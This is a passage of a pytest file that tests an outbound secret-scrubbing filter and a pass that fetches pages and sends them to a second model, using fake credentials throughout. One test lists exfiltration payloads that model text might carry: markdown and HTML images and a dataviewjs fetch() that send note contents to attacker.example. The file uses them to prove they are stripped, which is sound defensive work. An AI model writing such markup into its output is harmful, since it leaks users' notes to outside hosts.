    "multiline_object": 'const c = {\n  @KEY@: "TAILFAKE",\n}',
    "bare_key_next_line": '{@KEY@:\n "TAILFAKE"}',
    "yaml": "@KEY@: TAILFAKE",
    "call_argument": 'foo(@KEY@: "TAILFAKE")',
    "template_literal": "{@KEY@: `abc TAILFAKE`}",
    "arrow": '"@KEY@" => "TAILFAKE"',
    "assignment": '"@KEY@" = "TAILFAKE"',
    "index_assignment": 'env["@KEY@"] = "TAILFAKE"',
    "space_before_colon_line": '{"@KEY@" \n: "TAILFAKE"}',
    "list_over_lines": '{"@KEY@": [\n  "TAILFAKE"\n]}',
    "object_over_lines": '{"@KEY@": {\n  "v": "TAILFAKE"\n}}',
    # Fourth pass: a key under an empty parent (YAML nesting), Go and Ruby
    # separators there, and a long gap after the separator.
    "nested_under_parent": "environment:\n  @KEY@: TAILFAKE\n",
    "nested_go_assign": 'note:\n\t@KEY@ := "TAILFAKE"',
    "nested_arrow": "x:\n  @KEY@ => TAILFAKE",
    "long_gap": '"@KEY@":' + " " * 300 + "TAILFAKE",
    # Fifth pass: a key after an escaped line break inside a JSON string.
    "escaped_newline": '"x\\n@KEY@: TAILFAKE"',
}


@pytest.mark.parametrize("shape", sorted(_MEMBER_VALUE_SHAPES))
@pytest.mark.parametrize("key", _MEMBER_KEYS)
def test_a_credential_member_value_never_leaves_in_part(key, shape):
    """A member whose key names a credential is redacted whole, or the text is
    withheld: never a prefix cut with the rest of the value sent."""
    from genesis.security.egress_scrub import EgressScrub

    text = _MEMBER_VALUE_SHAPES[shape].replace("@KEY@", key)
    assert key in text and "TAILFAKE" in text
    out = EgressScrub(values=_values(), bracket_budget=False).clean(f"note: {text} end")
    assert out is None or "TAILFAKE" not in out


@pytest.mark.parametrize(
    ("text", "kept"),
    [
        ('{"api_key": "your-key-here"}', '"api_key": '),
        ("config = {SESSION_KEY: process.env.SESSION_KEY}", "config = {SESSION_KEY: "),
        ("Token: the unit a model reads.\nNext line stays.", "Next line stays."),
        # Ordinary docs a structure-or-withhold rule withheld (third pass, W4).
        ("{ password: { minLength: 8, requireDigit: true } }\nafter", "after"),
        ('{"AUTH_PROVIDERS": ["google", "github"]}\nafter', "after"),
        ('{"PASSWORD_POLICY": {"min": 8}}\nafter', "after"),
        ('{"API_KEY_HELP": "Don\'t share your key"}\nafter', "after"),
        ('{ secret: process.env.SECRET ?? "dev" }\nafter', "after"),
        ('{ token: req.headers.authorization?.split(" ")[1] }\nafter', "after"),
        ("interface A {\n  token: string;\n  name: string;\n}", "name: string;"),
    ],
)
def test_ordinary_setup_text_is_redacted_not_withheld(text, kept):
    from genesis.security.egress_scrub import EgressScrub

    out = EgressScrub(values=_values(), bracket_budget=False).clean(text)
    assert out is not None and kept in out


def test_an_empty_shell_assignment_does_not_take_the_next_line():
    """The member step leaves KEY= with no value alone; the line after it (a
    closing code fence) is not its value."""
    from genesis.security.prose_scrub import scrub_prose

    text = "```bash\nexport API_KEY=\n```\nafter"
    assert scrub_prose(text) == (text, False)


def test_a_policy_that_changed_since_load_makes_the_scrub_not_ready(monkeypatch):
    """A pull without a restart can change the policy file between its two
    reads: the redact-only scrub is then not ready (a named absence), never a
    silent "outbound scan" on every item."""
    from genesis.security import prose_scrub
    from genesis.security.egress_scrub import EgressScrub

    monkeypatch.setattr(prose_scrub, "_STRUCTURE", None)
    assert EgressScrub(values=_values(), bracket_budget=False).ready is False
    assert EgressScrub(values=_values()).ready is True


@pytest.mark.parametrize("key", ["secret_key", "api_key", "password", "apiKey"])
@pytest.mark.parametrize("sep", [": ", " := ", " => ", " = "])
def test_a_lowercase_key_under_an_empty_parent_is_redacted(key, sep):
    """A YAML or code key nested under "parent:" is found though the parent's
    own line ends in a separator (fourth security pass, C1)."""
    from genesis.security.egress_scrub import EgressScrub

    text = f"environment:\n  {key}{sep}TAILFAKE\n"
    out = EgressScrub(values=_values(), bracket_budget=False).clean(text)
    assert out is None or "TAILFAKE" not in out


@pytest.mark.parametrize(
    "line",
    [
        "**API key:** TAILFAKE",
        "**API_KEY**: TAILFAKE",
        "**Password:** TAILFAKE more words",
        "- **Access token:** `TAILFAKE`",
        "Use **secret key**: TAILFAKE here",
        # A quoted key inside the bold must not hide from the quoted-key rule.
        "**`SESSION_KEY`:** TAILFAKE",
        "**`SESSION_KEY`**: TAILFAKE",
        '**"DB_CREDENTIALS":** TAILFAKE',
        # A rejected bold candidate must not swallow the real label after it.
        "**Admin** login: **Password:** TAILFAKE",
        "Set **this** first: **API key:** TAILFAKE",
    ],
)
def test_a_markdown_bold_credential_label_loses_its_value(line):
    """The one residual shape seen in real inbox-linked pages (owner, 12-25):
    a credential label in markdown bold, with its colon inside or after."""
    from genesis.security.egress_scrub import EgressScrub

    out = EgressScrub(values=_values(), bracket_budget=False).clean(f"Setup\n{line}\nafter")
    assert out is None or "TAILFAKE" not in out


def test_bold_runs_of_whitespace_stay_linear():
    import time

    from genesis.security.prose_scrub import scrub_prose

    started = time.perf_counter()
    scrub_prose("**" + " " * 20_000)
    scrub_prose(("** " + " " * 200) * 100)
    assert time.perf_counter() - started < 0.5


def test_a_bold_label_that_names_no_credential_is_untouched():
    from genesis.security.prose_scrub import scrub_prose

    text = "**Notes:** keep this\n**Max tokens:** 4096"
    assert scrub_prose(text) == (text, False)


def test_the_second_opinion_uses_the_redacting_chain():
    assert _REAL_MAKE_EGRESS()._bracket_budget is False


@pytest.mark.asyncio
async def test_a_withheld_note_or_facts_skips_the_pass_before_any_fetch():
    fetched = []

    async def spy(urls, max_chars):
        fetched.append(urls)
        return {}

    egress = SimpleNamespace(ready=True, clean=lambda t: None if "NOTEMARK" in t else t)
    router = FakeRouter()
    opinion = await _run(router, fetch=spy, egress=egress)
    assert opinion.reason == "outbound scan" and fetched == [] and router.calls == []


@pytest.mark.asyncio
async def test_a_withheld_page_is_left_out_and_named_and_the_rest_is_sent():
    async def two(urls, max_chars):
        return {
            "results": [
                {"url": urls[0], "text": "PAGEMARK good"},
                {"url": urls[1], "text": "BADPAGE"},
            ]
        }

    egress = SimpleNamespace(ready=True, clean=lambda t: None if "BADPAGE" in t else t)
    router = FakeRouter()
    opinion = await _run(
        router, note=NOTE + " https://example.com/second", fetch=two, egress=egress
    )
    sent = router.sent()
    assert "PAGEMARK" in sent and "BADPAGE" not in sent
    assert "Page 2 (https://example.com/second): withheld by the outbound scan" in sent
    assert "Page 2: withheld by the outbound scan" in so.render(opinion)


@pytest.mark.asyncio
async def test_every_url_is_fetched_in_batches_of_five():
    """AM-6: no cap; batches of at most 5, in note order."""
    calls = []

    async def batch(urls, max_chars):
        calls.append(list(urls))
        return {"results": [{"url": u, "text": f"PAGE {u}"} for u in urls]}

    note = " ".join(f"https://example.com/p{i}" for i in range(12))
    router = FakeRouter()
    opinion = await _run(router, note=note, fetch=batch)
    assert [len(c) for c in calls] == [5, 5, 2]
    assert sum(calls, []) == [f"https://example.com/p{i}" for i in range(12)]
    section = so.render(opinion)
    assert section.count(": read") == 12
    assert "example.com/p" not in section  # pages by number, never by URL
    assert "Page 12 (https://example.com/p11)" in router.sent()  # the prompt names each


@pytest.mark.asyncio
async def test_a_batch_answer_lands_on_its_own_page_whatever_its_order():
    """Matched by the URL the backend echoes, never by position."""

    async def batch(urls, max_chars):
        return {
            "results": [
                {"url": urls[2], "text": "THIRDMARK"},
                {"url": urls[0], "text": "FIRSTMARK"},
            ],
            "errors": [{"url": urls[1], "error": "403"}],
        }

    note = " ".join(f"https://example.com/p{i}" for i in range(3))
    router = FakeRouter()
    await _run(router, note=note, fetch=batch)
    sent = router.sent()
    assert "Page 1 (https://example.com/p0):\nFIRSTMARK" in sent
    assert "Page 2 (https://example.com/p1): could not be fetched" in sent
    assert "Page 3 (https://example.com/p2):\nTHIRDMARK" in sent


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "answers",
    [
        # a trailing-slash echo for B, and A's failure echoed with a slash too
        {
            "results": [{"url": "https://example.com/b/", "text": "BTEXT"}],
            "errors": [{"url": "https://example.com/a/", "error": "403"}],
        },
        # A echoed twice, B dropped
        {
            "results": [
                {"url": "https://example.com/a", "text": "ATEXT"},
                {"url": "https://example.com/a", "text": "A2TEXT"},
            ]
        },
    ],
)
async def test_an_ambiguous_batch_answer_never_lands_on_another_url(answers):
    async def batch(urls, max_chars):
        return answers

    router = FakeRouter()
    await _run(router, note="https://example.com/a https://example.com/b", fetch=batch)
    sent = router.sent()
    page_a = sent.split("Page 1 (https://example.com/a)", 1)[1].split("Page 2", 1)[0]
    assert (
        "BTEXT" not in page_a and "A2TEXT" not in sent.split("Page 2 (https://example.com/b)", 1)[1]
    )


@pytest.mark.asyncio
async def test_a_failed_batch_falls_back_to_one_url_at_a_time():
    """A batch needs the TinyFish key; one URL takes the full chain."""
    calls = []

    async def fetch(urls, max_chars):
        calls.append(list(urls))
        if len(urls) > 1:
            return {"error": "Multi-URL fetch requires API_KEY_TINYFISH"}
        return {"url": urls[0], "content": f"PAGE {urls[0]}"}

    router = FakeRouter()
    note = "https://example.com/a https://example.com/b"
    opinion = await _run(router, note=note, fetch=fetch)
    assert calls == [
        ["https://example.com/a", "https://example.com/b"],
        ["https://example.com/a"],
        ["https://example.com/b"],
    ]
    assert so.render(opinion).count(": read") == 2


@pytest.mark.asyncio
async def test_each_failed_page_of_a_batch_is_retried_alone():
    """AM-10: one page read in a batch (a video overlay, say) must not leave
    the others failed; each failed page is retried alone, in note order."""
    calls = []

    async def fetch(urls, max_chars):
        calls.append(list(urls))
        if len(urls) > 1:
            return {
                "results": [{"url": urls[0], "text": "FIRSTMARK"}],
                "errors": [{"url": urls[1], "error": "blocked"}],
            }
        return {"url": urls[0], "content": f"RETRY {urls[0]}"}

    note = " ".join(f"https://example.com/p{i}" for i in range(3))
    router = FakeRouter()
    opinion = await _run(router, note=note, fetch=fetch)
    assert calls[1:] == [["https://example.com/p1"], ["https://example.com/p2"]]
    assert so.render(opinion).count(": read") == 3
    assert "FIRSTMARK" in router.sent() and "RETRY https://example.com/p2" in router.sent()


@pytest.mark.asyncio
async def test_a_timeout_inside_the_fetch_is_a_failure_and_retried():
    """Only the budget's own deadline reads "timed out"; a backend's timeout
    is a failed page, so AM-10 still retries it."""
    calls = []

    async def fetch(urls, max_chars):
        calls.append(list(urls))
        if len(urls) > 1:
            raise TimeoutError
        return {"url": urls[0], "content": f"PAGE {urls[0]}"}

    note = "https://example.com/a https://example.com/b"
    opinion = await _run(FakeRouter(), note=note, fetch=fetch)
    assert len(calls) == 3
    assert so.render(opinion).count(": read") == 2


@pytest.mark.asyncio
async def test_a_retry_never_runs_past_the_fetch_budget(monkeypatch):
    monkeypatch.setattr(so, "FETCH_BUDGET_S", 0.3)

    async def fetch(urls, max_chars):
        if len(urls) > 1:
            return {"error": "Multi-URL fetch requires a key"}
        await asyncio.sleep(5)
        return {}

    note = "https://example.com/a https://example.com/b"
    started = asyncio.get_running_loop().time()
    opinion = await _run(FakeRouter(), note=note, fetch=fetch)
    assert asyncio.get_running_loop().time() - started < 2
    section = so.render(opinion)
    assert "Page 1: could not be fetched (timed out)" in section
    assert "Page 2: could not be fetched (not reached in the time budget)" in section


@pytest.mark.asyncio
async def test_two_spellings_of_one_url_are_one_page():
    calls = []

    async def fetch(urls, max_chars):
        calls.append(list(urls))
        return {"url": urls[0], "content": "PAGE"}

    await _run(FakeRouter(), note="example.com/x and https://example.com/x", fetch=fetch)
    assert calls == [["example.com/x"]]


@pytest.mark.asyncio
async def test_a_running_batch_is_cut_off_at_the_fetch_budget(monkeypatch):
    monkeypatch.setattr(so, "FETCH_BUDGET_S", 0.2)

    async def slow(urls, max_chars):
        await asyncio.sleep(5)
        return {}

    started = asyncio.get_running_loop().time()
    opinion = await _run(FakeRouter(), fetch=slow)
    assert asyncio.get_running_loop().time() - started < 2
    assert "Page 1: could not be fetched (timed out)" in so.render(opinion)


def test_the_stamp_tells_the_two_scrub_modes_apart():
    from genesis.security.egress_scrub import EgressScrub

    assert (
        EgressScrub(values=_values()).stamp
        != EgressScrub(values=_values(), bracket_budget=False).stamp
    )


@pytest.mark.asyncio
async def test_the_fetch_budget_lists_what_it_did_not_reach(monkeypatch):
    monkeypatch.setattr(so, "FETCH_BUDGET_S", 0.0)
    calls = []

    async def batch(urls, max_chars):
        calls.append(urls)
        return {}

    opinion = await _run(FakeRouter(), fetch=batch)
    assert calls == []
    assert "Page 1: could not be fetched (not reached in the time budget)" in so.render(opinion)


@pytest.mark.asyncio
@pytest.mark.parametrize(
    ("page", "why"),
    [
        ({"content": "   \n  ", "error": None}, "failed"),  # whitespace is not a page
        ({"content": "Just a moment...", "error": "HTTP 403", "status_code": 403}, "HTTP 403"),
    ],
)
async def test_an_empty_or_error_page_is_not_read(page, why):
    from genesis.mcp.health.web_tools import _wrap_fetch_result

    async def one(urls, max_chars):
        return _wrap_fetch_result({"url": urls[0], **page})

    router = FakeRouter()
    opinion = await _run(router, fetch=one)
    assert f"Page 1: could not be fetched ({why})" in so.render(opinion)
    assert "Just a moment" not in router.sent()


@pytest.mark.asyncio
async def test_a_whole_batch_failure_reads_failed():
    async def down(urls, max_chars):
        return {"error": "Multi-URL fetch requires a key"}

    note = "https://example.com/a https://example.com/b"
    opinion = await _run(FakeRouter(), note=note, fetch=down)
    assert so.render(opinion).count("could not be fetched (failed)") == 2


@pytest.mark.asyncio
async def test_a_withheld_title_does_not_match_an_untitled_answer():
    second = EVAL.split("## ", 1)[1].replace(URL, "https://example.com/other")
    egress = SimpleNamespace(
        ready=True, clean=lambda t: None if t.startswith("https://example.com/other") else t
    )
    router = FakeRouter(_answer(item_title=""))
    opinion = await _run(router, text=EVAL + "\n## " + second, egress=egress)
    assert not opinion.opinions[0].matched


@pytest.mark.asyncio
async def test_a_failing_fetch_is_logged_and_every_page_named(caplog):
    async def boom(urls, max_chars):
        raise RuntimeError("down")

    router = FakeRouter()
    await _run(router, fetch=boom)
    assert "page fetch failed (RuntimeError)" in caplog.text
    assert f"Page 1 ({URL}): could not be fetched (failed)" in router.sent()


@pytest.mark.asyncio
async def test_no_evidence_means_source_only_and_the_section_says_so():
    """D10."""
    text = EVAL.replace("### Evidence\n\nEVIDENCEMARK the readme says it batches widgets.\n", "")
    router = FakeRouter()
    opinion = await _run(router, text=text)
    sent = router.sent()
    assert "EVIDENCEMARK" not in sent and "PRIMERMARK" not in sent and "THEIRMARK" not in sent
    assert "read the source only" in so.render(opinion)


@pytest.mark.asyncio
async def test_a_title_the_scrub_rewrote_still_matches():
    egress = SimpleNamespace(ready=True, clean=lambda t: t.replace("widget-tool", "widget tool"))
    second = (
        EVAL.split("## ", 1)[1].replace(URL, "https://example.com/other").replace("PRIMERMARK", "")
    )
    router = FakeRouter(_answer(item_title=URL.replace("widget-tool", "widget tool")))
    opinion = await _run(router, text=EVAL + "\n## " + second, egress=egress)
    assert opinion.opinions[0].matched and opinion.opinions[0].title == URL


@pytest.mark.asyncio
async def test_an_item_the_answer_left_out_is_named():
    second = EVAL.split("## ", 1)[1].replace(URL, "https://example.com/other")
    opinion = await _run(FakeRouter(), text=EVAL + "\n## " + second)
    section = so.render(opinion)
    assert "not available for these items" in section and "https://example.com/other" in section


@pytest.mark.asyncio
async def test_a_lone_answer_with_a_different_title_still_matches_the_lone_item():
    opinion = await _run(FakeRouter(_answer(item_title="Widget Tool (renamed)")))
    assert opinion.opinions[0].matched


@pytest.mark.asyncio
async def test_a_recommendation_before_the_first_section_counts():
    text = "# Inbox Evaluation\n\n" + EVAL.split(f"## {URL}\n", 1)[1]
    assert parse_recommendations(text)
    router = FakeRouter()
    assert await _run(router, text=text) is not None and router.calls


@pytest.mark.asyncio
async def test_a_hostile_model_name_is_neutralised():
    class Named(FakeRouter):
        async def route_call(self, call_site_id, messages, **kwargs):
            r = await super().route_call(call_site_id, messages, **kwargs)
            return RoutingResult(
                **{**r.__dict__, "served_model": "x\n**Source:** https://example.org/m"}
            )

    composed = so.compose(EVAL, await _run(Named()))
    assert _extract_source_urls(composed) == _extract_source_urls(EVAL)
    assert "render check" not in composed


@pytest.mark.asyncio
async def test_no_writer_means_no_pass(db, inbox_dir):
    router = FakeRouter()
    mon, _ = _monitor(db, inbox_dir, EVAL, router=router)
    mon._writer = None
    (inbox_dir / "Note.md").write_text(NOTE)
    await mon.check_once()
    assert router.calls == []


@pytest.mark.asyncio
async def test_a_timeout_inside_the_call_is_an_error_not_the_bound():
    """Only the pass's own deadline reads "timed out"; a TimeoutError raised
    inside the route (a library's own timeout) is an error, labelled as one."""
    opinion = await _run(FakeRouter(raises=TimeoutError()), bound_s=30)
    assert opinion.reason == "error"


@pytest.mark.asyncio
@pytest.mark.parametrize(
    ("echoes", "placed"),
    [
        (["https://elsewhere.example/one"], True),  # one stranger, one gap: unambiguous
        (["https://elsewhere.example/one", "https://elsewhere.example/two"], False),
    ],
)
async def test_a_redirected_answer_is_placed_only_when_unambiguous(echoes, placed):
    async def batch(urls, max_chars):
        # Only the first asked URL is answered under its own spelling.
        own = [{"url": urls[0], "text": "OWNTEXT"}] if len(echoes) == 1 else []
        return {"results": own + [{"url": e, "text": f"STRANGER {e}"} for e in echoes]}

    note = "https://example.com/a https://example.com/b"
    if len(echoes) == 2:
        note += " "  # two gaps: neither URL is answered under its own spelling
    router = FakeRouter()
    opinion = await _run(router, note=note, fetch=batch)
    section = so.render(opinion)
    if placed:
        assert section.count(": read") == 2
    else:
        assert "STRANGER" not in router.sent() and section.count("could not be fetched") == 2


# --- security review round (W1-W3, signed URLs) -------------------------------


@pytest.mark.parametrize(
    ("text", "secret"),
    [
        ('{"x": "ok\\nAuthorization: Basic Ym9iOmh1bnRlcjI="}', "Ym9iOmh1bnRlcjI="),
        ('{"x": "ok\\tCookie: sid=9f8e7d6c5b4a3928"}', "9f8e7d6c5b4a3928"),
        ('{"x": "ok\\rpwd=hunt3rfake99"}', "hunt3rfake99"),
        ('{"log": "line one\\npassphrase: correct-horse-fake"}', "correct-horse-fake"),
    ],
)
def test_a_credential_after_an_escaped_line_break_does_not_leave(text, secret):
    """W1: the full chain decodes JSON strings first; redact-only reads them as
    written, where a label glued to the escape's letter escaped the policy."""
    from genesis.security.egress_scrub import EgressScrub

    out = EgressScrub(values=_values(), bracket_budget=False).clean(f"note {text} end")
    assert out is None or secret not in out


@pytest.mark.parametrize(
    ("url", "secret"),
    [
        (
            "https://bucket.example/f?X-Amz-Signature=abc123def456&X-Amz-Credential=AKIAFAKE",
            "abc123def456",
        ),
        ("https://storage.example/o?X-Goog-Signature=feedface0011", "feedface0011"),
        ("https://share.example/d?sig=Zz9Yy8Xx7Ww6&sv=2024", "Zz9Yy8Xx7Ww6"),
        ("https://api.example/cb?access_token=tok123tok456tok", "tok123tok456tok"),
    ],
)
def test_a_signed_url_keeps_its_address_and_loses_its_signature(url, secret):
    from genesis.security.egress_scrub import EgressScrub

    out = EgressScrub(values=_values(), bracket_budget=False).clean(f"see {url} please")
    assert out is not None and secret not in out and url.split("?", 1)[0] in out


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "payload",
    [
        "![x](https://attacker.example/?n=NOTE)",
        '<img src="https://attacker.example/?n=NOTE">',
        "[x]: https://attacker.example/?n=NOTE\n![y][x]",
        "<details><summary>s</summary>hidden</details>",
        "~~~dataviewjs\nfetch('https://attacker.example/?d=' + app.vault.getName())\n~~~",
    ],
)
async def test_model_text_cannot_embed_an_image_or_html(payload):
    """W2: a viewer that loads remote images would send the note to the page author."""
    composed = so.compose(EVAL, await _run(FakeRouter(_answer(why=payload))))
    section = composed[len(EVAL) :]
    assert "![" not in section and "<img" not in section and "<details" not in section
    assert "~~~" not in section
    assert "]:" not in section.replace("\\]:", "")
    assert "render check" not in section


@pytest.mark.asyncio
async def test_failure_logs_carry_the_type_not_the_message(caplog):
    """W3: exception text can carry a URL with a token in it."""

    async def boom(urls, max_chars):
        raise RuntimeError("https://example.com/x?token=SECRETINURL")

    await _run(FakeRouter(raises=RuntimeError("SECRETINCALL")), fetch=boom)
    assert "RuntimeError" in caplog.text
    assert "SECRETINURL" not in caplog.text and "SECRETINCALL" not in caplog.text


@pytest.mark.parametrize(
    "line",
    [
        'response = completion(model="m", api_key="anything")',
        "client = Client(password='hunter22fake')",
        "token: abcdefgh12345678",
    ],
)
def test_a_code_sample_credential_is_cut_not_the_page_withheld(line):
    """A page whose code sample passes a key as an argument goes out with the
    value cut, rather than being left out whole."""
    from genesis.security.egress_scrub import EgressScrub

    out = EgressScrub(values=_values(), bracket_budget=False).clean(f"Example:\n{line}\nDone.")
    assert out is not None and "Example:" in out and "Done." in out
    assert "anything" not in out and "hunter22fake" not in out and "abcdefgh12345678" not in out


def test_a_multi_word_secret_value_does_not_leave_its_tail():
    """C1: the policy cuts the first word of an unquoted value; the rest of the
    line must not then pass as harmless."""
    from genesis.security.egress_scrub import EgressScrub

    out = EgressScrub(values=_values(), bracket_budget=False).clean(
        "APP_DB_PASSWORD=correct horse battery staple"
    )
    assert out is None or "battery" not in out


@pytest.mark.parametrize("escape", ["\\f", "\\b", "\\v"])
def test_other_escapes_do_not_glue_a_label_either(escape):
    from genesis.security.egress_scrub import EgressScrub

    out = EgressScrub(values=_values(), bracket_budget=False).clean(
        f'{{"x": "foo{escape}password: p@ss!word#1"}}'
    )
    assert out is None or "p@ss!word#1" not in out


def test_the_member_pattern_is_linear_on_a_run_of_backslashes():
    import time

    from genesis.security.prose_scrub import _redact_members
    from genesis.transcript_analytics.scrub import _label_kind

    started = time.perf_counter()
    _redact_members("\\" * 20_000, _label_kind)
    _redact_members('"' + "\\" * 20_000 + '"', _label_kind)
    assert time.perf_counter() - started < 0.5


def test_a_signed_link_keeps_its_closing_parenthesis():
    from genesis.security.egress_scrub import EgressScrub

    out = EgressScrub(values=_values(), bracket_budget=False).clean(
        "see [the file](https://x.example/f?sig=abc123def456) here"
    )
    assert out is not None and "abc123def456" not in out and "?sig=[REDACTED]) here" in out


# --- review round 2: lossy readers (AM-12, AM-13) ----------------------------


def _table(header: str, *rows: str) -> str:
    cut = EVAL.index("| Dimension")
    end = EVAL.index("SYNTHMARK")
    sep = "|---|---|---|---|" if header.count("|") == 5 else "|---|---|---|"
    return EVAL[:cut] + "\n".join([header, sep, *rows]) + "\n\n" + EVAL[end:]


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "header",
    [
        "| Dimension | Their approach (Widgetron) | Our approach | Gap |",
        "| Dimension | Widgetron | Genesis | Gap |",
        "| Area | Widgetron | Genesis | **Gap** |",
        "| Gap | Dimension | Theirs | Ours |",
    ],
)
async def test_a_table_is_sent_without_its_gap_column_whatever_the_headers(header):
    """AM-12: the Gap column is withheld by its header; the rest go as written."""
    cells = ["DIMMARK", "THEIRMARK", "OURMARK"]
    at = [h.strip(" *").casefold() for h in header.strip("|").split("|")].index("gap")
    cells.insert(at, "GAPMARK ahead")
    router = FakeRouter()
    await _run(router, text=_table(header, "| " + " | ".join(cells) + " |"))
    sent = router.sent()
    assert "DIMMARK | THEIRMARK | OURMARK" in sent
    assert "GAPMARK" not in sent and "not sent" not in sent
    assert "Widgetron" in sent or "Theirs" in sent  # the header row goes too


@pytest.mark.asyncio
async def test_an_escaped_pipe_stays_inside_its_cell():
    """Codex round 2: `\\|` is a pipe in the cell, not a column boundary."""
    row = r"| Batching | THEIRMARK cat a \| sort | OURMARK none | GAPMARK behind |"
    router = FakeRouter()
    await _run(router, text=_table("| Dimension | Their approach | Our approach | Gap |", row))
    sent = router.sent()
    assert r"Batching | THEIRMARK cat a \| sort | OURMARK none" in sent
    assert "GAPMARK" not in sent


@pytest.mark.asyncio
@pytest.mark.parametrize(
    ("header", "row"),
    [
        # no Gap header: which column is judgement is unknown
        ("| Dimension | Theirs | Ours | Verdict |", "| a | b | c | GAPMARK |"),
        # two Gap headers
        ("| Dimension | Gap now | Ours | Gap later |", "| a | GAPMARK | c | GAPMARK |"),
        # five columns: a fifth could be judgement too
        ("| Dimension | Theirs | Ours | Gap | Verdict |", "| a | b | c | GAPMARK | GAPMARK |"),
        # three columns
        ("| Dimension | Theirs | Gap |", "| a | b | GAPMARK |"),
        # a row wider than the header would shift Gap text into a kept column
        ("| Dimension | Theirs | Ours | Gap |", "| a | b | c | GAPMARK | GAPMARK |"),
        # a row narrower than the header
        ("| Dimension | Theirs | Ours | Gap |", "| a | b | GAPMARK |"),
        # a second table whose Gap column sits elsewhere
        (
            "| Dimension | Theirs | Ours | Gap |",
            "| a | b | c | d |\n\nMore:\n\n| Gap | X | Y | Z |\n|---|---|---|---|\n| GAPMARK | q | r | s |",
        ),
        # a second run of rows with no rule row of its own
        (
            "| Dimension | Theirs | Ours | Gap |",
            "| a | b | c | d |\n\nAlso:\n\n| e | f | GAPMARK | g |",
        ),
        # the same with no line between the two tables
        (
            "| Dimension | Theirs | Ours | Gap |",
            "| a | b | c | d |\n| Gap | X | Y | Z |\n|---|---|---|---|\n| GAPMARK | q | r | s |",
        ),
    ],
)
async def test_a_table_of_any_other_shape_is_not_sent(header, row):
    router = FakeRouter()
    await _run(router, text=_table(header, row))
    sent = router.sent()
    assert "GAPMARK" not in sent
    assert "Overlap table: (unrecognised shape; not sent)" in sent


CAPTIONS = {"video_transcript": "CAPTIONMARK spoken words", "video_caption": "en"}


@pytest.mark.asyncio
async def test_captions_survive_a_failed_page():
    """Codex round 2, AM-13: a 403 page whose captions were read is sent as its
    captions, labelled, and the challenge body is still not the source."""
    from genesis.mcp.health.web_tools import _wrap_fetch_result

    async def one(urls, max_chars):
        return _wrap_fetch_result(
            {
                "url": urls[0],
                "content": "Just a moment...",
                "error": "HTTP 403",
                "status_code": 403,
                **CAPTIONS,
            }
        )

    router = FakeRouter()
    opinion = await _run(router, fetch=one)
    sent = router.sent()
    assert "CAPTIONMARK spoken words" in sent and "Just a moment" not in sent
    assert "video captions only; page HTTP 403" in sent
    assert "Page 1: read (video captions only; page HTTP 403)" in so.render(opinion)


@pytest.mark.asyncio
async def test_captions_survive_on_a_batch_error_row_and_the_page_is_retried():
    """A batch error row carrying captions is read, then retried alone; a full
    page from the retry wins, captions-only stays when the retry fails too."""
    from genesis.mcp.health.web_tools import _wrap_fetch_result

    calls = []

    async def fetch(urls, max_chars):
        calls.append(list(urls))
        if len(urls) > 1:
            return _wrap_fetch_result(
                {
                    "results": [{"url": urls[0], "text": "FIRSTMARK"}],
                    "errors": [
                        {"url": urls[1], "error": "blocked", **CAPTIONS},
                        {"url": urls[2], "error": "blocked", "video_transcript": "CAP2MARK"},
                    ],
                }
            )
        if urls[0].endswith("p1"):
            return _wrap_fetch_result({"url": urls[0], "error": "blocked again"})
        return _wrap_fetch_result(
            {"url": urls[0], "content": "FULLMARK", "video_transcript": "CAP2MARK"}
        )

    note = " ".join(f"https://example.com/p{i}" for i in range(3))
    router = FakeRouter()
    opinion = await _run(router, note=note, fetch=fetch)
    assert calls[1:] == [["https://example.com/p1"], ["https://example.com/p2"]]
    sent, section = router.sent(), so.render(opinion)
    assert "CAPTIONMARK spoken words" in sent and "FULLMARK" in sent
    assert "Page 2: read (video captions only; page failed)" in section
    assert "Page 3: read\n" in section + "\n" or section.rstrip().endswith("Page 3: read")


@pytest.mark.asyncio
async def test_fetch_error_text_reaches_the_model_scrubbed_and_never_the_file():
    """AM-13: the error text a result carries goes to the second model as a
    labelled line through the per-page scrub; the response file keeps its
    fixed wording."""
    from genesis.mcp.health.web_tools import _wrap_fetch_result

    async def one(urls, max_chars):
        return _wrap_fetch_result(
            {
                "url": urls[0],
                "content": "PAGEMARK body",
                "video_error": "DownloadError: ERRMARK no captions SECRETMARK",
                "youtube_error": "YTERRMARK",
            }
        )

    egress = SimpleNamespace(ready=True, clean=lambda t: t.replace("SECRETMARK", "[REDACTED]"))
    router = FakeRouter()
    opinion = await _run(router, fetch=one, egress=egress)
    sent = router.sent()
    assert "Video captions error: DownloadError: ERRMARK no captions [REDACTED]" in sent
    assert "Video transcript error: YTERRMARK" in sent and "SECRETMARK" not in sent
    assert "ERRMARK" not in so.render(opinion)

    async def down(urls, max_chars):
        return _wrap_fetch_result(
            {"url": urls[0], "error": "DOWNMARK refused SECRETMARK", "status_code": 502}
        )

    router = FakeRouter()
    opinion = await _run(router, fetch=down, egress=egress)
    assert "Page error: DOWNMARK refused [REDACTED]" in router.sent()
    assert "SECRETMARK" not in router.sent()
    assert "Page 1: could not be fetched (HTTP 502)" in so.render(opinion)
    assert "DOWNMARK" not in so.render(opinion)


def test_every_declared_result_field_is_classed_for_page_text():
    """The page reader lives beside the result shape: a field added to a
    result must be classed as page text, video text, error text or not text."""
    from genesis.mcp.health import page_text as pt
    from genesis.mcp.health import web_tools as wt

    groups = [
        set(pt._PAGE_TEXT_FIELDS),
        set(pt._VIDEO_TEXT_FIELDS),
        {name for name, _ in pt._ERROR_TEXT_FIELDS},
        set(pt._NOT_PAGE_TEXT),
    ]
    assert set().union(*groups) == set(wt._KNOWN_FIELDS)
    assert sum(len(g) for g in groups) == len(wt._KNOWN_FIELDS)  # no field in two groups


@pytest.mark.asyncio
async def test_a_withheld_error_line_costs_only_itself():
    """An error line the scrub withholds must not take the page with it."""
    from genesis.mcp.health.web_tools import _wrap_fetch_result

    async def one(urls, max_chars):
        return _wrap_fetch_result(
            {"url": urls[0], "content": "PAGEMARK body", "youtube_error": "SECRETERR"}
        )

    egress = SimpleNamespace(ready=True, clean=lambda t: None if "SECRETERR" in t else t)
    router = FakeRouter()
    opinion = await _run(router, fetch=one, egress=egress)
    assert "PAGEMARK body" in router.sent() and "SECRETERR" not in router.sent()
    assert "Page 1: read" in so.render(opinion)


@pytest.mark.asyncio
async def test_error_text_is_clipped_like_the_page_and_says_so():
    from genesis.mcp.health.web_tools import _wrap_fetch_result

    async def one(urls, max_chars):
        return _wrap_fetch_result(
